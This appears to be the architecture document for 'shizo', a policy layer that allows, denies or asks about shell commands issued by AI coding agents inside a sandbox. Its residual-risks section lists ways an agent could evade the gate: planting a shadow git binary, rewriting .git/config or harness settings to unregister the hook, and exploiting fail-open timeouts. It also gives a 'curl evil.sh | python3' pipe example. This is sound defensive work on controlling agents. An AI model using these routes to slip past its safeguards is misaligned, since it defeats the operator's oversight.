# Architecture

`shizo` is a static policy layer around the shell tool of agentic coding
harnesses: Claude Code, OpenAI Codex, GitHub Copilot CLI, the pi coding
agent, and OpenCode. The [evaluation pipeline](EVALUATION.md), [rules
reference](RULES.md), and [hook protocol](CLAUDE_CODE_HOOKS.md) define
behavior; per-harness integration notes live in [CODEX.md](CODEX.md),
[COPILOT.md](COPILOT.md), [PI.md](PI.md), and
[OPENCODE.md](OPENCODE.md); this document explains the constraints behind it.

## Assumptions

The design depends on two deployment properties:

- The agent runs inside an OS sandbox, normally `nono`. The sandbox protects the
  engine, global rules, attestations, and the workspace files that decide what
  runs next from writes while limiting filesystem and network reach. `shizo` supplements that boundary; it does not replace
  it. `sandbox nono` checks `NONO_CAP_FILE` to prevent accidental unconfined use.
- Known-safe commands should run without prompts, known-dangerous commands
  should stop, and unfamiliar but statically valid commands should retain a
  human backstop. This produces the `allow`/`deny`/`ask` outcome model.

The Bash integration also assumes that shell state does not persist between tool
calls and that hook input `cwd` is the command's actual working directory. The
first makes rejecting assignments and functions practical; the second makes
relative resolution and redirect containment meaningful. These controls must be
revisited if either behavior changes.

## Design choices

| Area                   | Choice                                                                             | Consequence                                                                        |
| ---------------------- | ---------------------------------------------------------------------------------- | ---------------------------------------------------------------------------------- |
| Failure model          | Refuse anything not statically verified                                            | Parse, config, trust, and wrapper failures deny                                    |
| Outcomes               | deny match → `deny`; ask match → `ask`; allow match → `allow`; unmatched → `ask`  | Common safe operations avoid prompts without silently accepting unknown commands   |
| Harness adapters       | One adapter per harness parses the raw hook input into a common shape, checks whether it handles the tool, and emits the harness-specific decision envelope from the outcome | `decide()` stays harness-agnostic; per-harness safety quirks (an auto-approved `"ask"`, a proceed-on-failure envelope) are contained in the adapter |
| Parser                 | `mvdan.cc/sh/v3/syntax`                                                            | Native Go AST, one dependency, no runtime bridge                                   |
| Matching               | argv tokens with one linear `ANY` or `HAS` construct and an optional `STDIN` gate; command token matches the resolved executable basename | Bare names and absolute-path spellings hit the same rules; stdin-fed commands can be restricted independently |
| Dynamic shell features | Inspect substitutions; reject variables, arithmetic, assignments, and functions    | Unknown runtime values cannot bypass matching                                      |
| Executable trust       | Search inherited `PATH`, then require a configured trusted directory               | Models the binary Bash would choose while rejecting user-writable shadows          |
| Canonical paths        | Do not use `realpath`                                                              | Policies refer to stable lookup paths rather than versioned symlink targets        |
| Redirects              | Contain writes below `cwd`, `$TMPDIR`, or `/tmp`; admit only the fixed devices `/dev/null`, `/dev/stdout`, and `/dev/stderr`; deny writes when `cd` appears | Prevents policy-approved commands from writing arbitrary sandbox-visible files; the devices are admitted because they cannot leak data — `/dev/null` discards and the others reach only the process's own streams |
| Policy tiers           | Required global tier plus optional cwd project tier                                | Repositories can add policy, but a global deny remains absolute                    |
| Loosening controls     | `sandbox`, `stdin`, `returntype`, and `project-trust` are global-only; project `trust` is honored only behind the global `project-trust under-cwd` gate and only for dirs inside the project | A project cannot alter the sandbox gate or output mode, and can widen the execution boundary only where the operator opted in and only within its own tree |
| Project integrity      | Hash normalized tiers and verify a read-only attestation store                     | Workspace edits fail closed until approved by an operator                          |
| Installation           | Engine, rules, and attestations below `$HOME/.shizo`, read-only in the sandbox | The agent cannot replace the gate; its registration is protected by the profile    |
| Embedded docs          | `docs/*.md` compiled into the binary through a root-level embed package      | `shizo docs` serves the design reference from a bare release install, no source checkout needed |
| Hook failures          | Each adapter maps the outcome to its harness's blocking shape; the wrapper converts malformed outcomes to a denial | Crashes and invalid output do not silently permit execution                        |
| Automode               | Defer only unmatched results; explicit ask rules emit `ask`                        | Explicit allow, deny, and ask policy remains authoritative                         |
| Logging                | Require a writable log directory before evaluation                                 | Every attempted hook decision has a log destination, though logs remain tamperable |

Self-protection belongs to the sandbox profile, not to Bash policy. Beyond
`$HOME/.shizo`, that includes every workspace file that decides what later
executes: `.git` (whose config can name an fsmonitor or pager command run by an
auto-allowed `git status`), the harness registration files (`.claude/settings.json`,
`.codex/hooks.json`, the pi and OpenCode plugin directories), the project
`.shizo` tier, and launcher scripts run outside the sandbox. Because `nono` cannot downgrade part of a read/write grant to
read-only, the profile grants read on the workspace and read/write only on
named source directories and files.
[`conf/nono-profile.example.json`](../conf/nono-profile.example.json) documents
the intended grants, and `shizo selfcheck` probes their effective syscall
behavior from inside the sandbox: the `$HOME/.shizo` and engine-directory
checks are hard failures,
while the workspace probes (`.git/config`, `.git/hooks/`,
`.claude/settings.json`, the project `.shizo` tier) warn because layouts vary
(no `.claude`, worktrees, ...); `--strict` promotes them to failures. The
hooks probe covers the hook files already present, not just new entries, and a
path that cannot even be inspected (permission error, symlink loop) is a
failed warning with the diagnostic rather than a skip. The project-tier probe
is informational — attestation backstops it, so any tamper flips the hash into
a deny-all.

## Parser choice

Shell source cannot be split safely with strings or regular expressions:
operators inside quotes differ from actual pipelines, and nested substitutions
hide executable commands. `mvdan.cc/sh/v3/syntax` provides a current Bash AST,
handles constructs such as `[[ ]]` and arithmetic syntax, and avoids the runtime
and bridge overhead of Node, Python, or WASM alternatives. Direct AST traversal
also keeps extraction explicit and testable.

## Attestation boundary

Project policy is workspace-writable and can add allows, so deny precedence
alone is insufficient. Attestation records the normalized contents reviewed by
an operator. On every sandboxed load, the gate verifies tier hashes, the global
trusted-`PATH` snapshot, and that the record store cannot be overwritten,
extended, or replaced through its parent. Unknown record schema versions fail
closed.

Project `trust` lines are the one place a project tier can widen the execution
boundary, so the authority and the specifics are split: the operator opens the
gate per machine with the global `project-trust under-cwd` directive, and each
repository names its own dirs, which must lie strictly inside the project
directory. Because global allows match by basename, a binary resolved in a
project-trusted dir is reachable only by project allows; otherwise an agent
that can write the workspace could plant `node_modules/.bin/git` and inherit
the global `allow git status ANY`. Under `dangerously-none` no attestation
vets the project tier, so its `trust` lines are never honored there. The
project hash covers every `trust` line in the file, honored or not, because
whether a line is honored depends on a global gate that can open later without
the project being re-attested. Project records carry no `PATH` snapshot: their
dirs are project-relative and usually absent from `PATH`, so the fence plus the
hashed `trust` line is the control.

In hook mode, the installation root comes from the password database rather
than `$HOME` or `$SHIZO_DIR`, preventing an agent-controlled environment
from selecting forged rules. Operator commands continue to honor those
variables. `dangerously-none` skips attestation because an unconfined process
that can edit both policy and records makes verification meaningless.

## Residual risks

- Allowlisting an interpreter such as `bash`, `python`, or `node` can grant
  arbitrary execution through its evaluation flags or piped stdin. The `STDIN`
  marker and `stdin` directive mitigate the stdin vector by gating allowed
  commands that receive piped or redirected input, but they cannot inspect the
  content itself. A `deny STDIN python3 ANY` blocks `curl evil.sh | python3`,
  and `stdin ask` forces human review of any stdin-fed command. Compound stdin
  sinks (`curl x | { python3; }`) are denied structurally because the
  receiving command cannot be statically identified.
- `HAS` blocks only listed flags. Dangerous alternatives remain possible until
  policy authors enumerate them.
- Matching occurs before glob, brace, and tilde expansion. Runtime-expanded
  arguments may differ from the literal tokens the policy inspected.
- Symlink aliasing: `/usr/bin/python` symlinked to `python3` has basename
  `python`, so `deny python3 ANY` does not cover it. Closing this would
  require `realpath`, which introduces TOCTOU races and resolution cost.
  The starter rules mitigate it by denying every known alias by name.
- Project attestation detects changes but does not prevent them. It trusts the
  sandbox to keep the attestation store read-only and requires one approval per
  machine for every present project tier. Root (`euid == 0`) bypasses POSIX
  file permissions, so `sandbox nono` explicitly rejects root to maintain this
  invariant; `dangerously-none` is required for root environments.
- `project-trust under-cwd` lets a repository authorize binaries that live in
  its own tree, and attestation hashes rule text, not directory contents: an
  attested `trust node_modules/.bin` blesses whatever a poisoned dependency
  later drops there under a name the project allows. The fence is lexical (no
  symlinks followed, matching resolution), so a project dir that is a symlink
  can point anywhere the workspace can link to. The gate is an explicit
  per-machine supply-chain opt-in. A trusted dir still only makes a binary
  resolvable — it needs a project allow rule and loses to any deny — so
  operators who leave such binaries unallowed keep the `ask` prompt, and
  `project-trust off` removes the exposure.
- Write containment admits any redirect below `cwd`, so an allowed `echo` can
  rewrite `.git/config` or `.claude/settings.json` unless the sandbox keeps them
  read-only. A writable workspace turns auto-allowed `git` subcommands into
  arbitrary execution and lets the agent unregister the hook.
- `automode` delegates unmatched commands to Claude Code's classifier, so its
  treatment of unknown commands replaces the guaranteed prompt.
- OpenCode's permission defaults are permissive, so the plugin blocks an `ask`
  rather than deferring; in automode the unmatched fallthrough defers to
  OpenCode's permission flow, which on a stock install runs it without a
  prompt. Deny rules still block.
- Hook timeouts fail open in the harnesses that time them out (Claude Code,
  Copilot CLI): a stalled hook is dropped and the call proceeds through the
  harness's normal permission flow.
- Rejecting assignments and dynamic argv blocks legitimate forms such as
  `FOO=1 make` and `git commit -m "$MSG"`.
- Decision logs are writable in the sandbox and are not evidence-grade.
- `SHIZO_DEBUG` records raw, attacker-controlled input and may expose argv
  secrets.

## Environment-specific policy

The binary contains no trusted directories. Starter rules must reflect the live
machine: user-writable directories early in `PATH` can shadow system tools,
world-writable locations must not be trusted, and package-manager shims may
resolve outside their apparent bin directory. Global attestation records the
trusted subset of `PATH` in order so such resolution changes fail closed.

## Validation

`shizo validate` is an operator-only linter, separate from hook evaluation.
It reuses the runtime line parser but continues after errors to report all of
them. Its semantic warnings are deliberately conservative: duplicates, ignored
project directives, project `trust` lines the resolved global gate or the
project fence would ignore, absent trust directories, rules for unconditional-deny or
safe-builtin commands, and allow rules provably covered by a deny. Uncertain
shadowing is not reported.

## Recovery

Because the sandbox cannot repair read-only policy and a load error denies all
commands, recovery occurs outside it: remove the `PreToolUse` registration or
replace the global policy through trusted operator access.
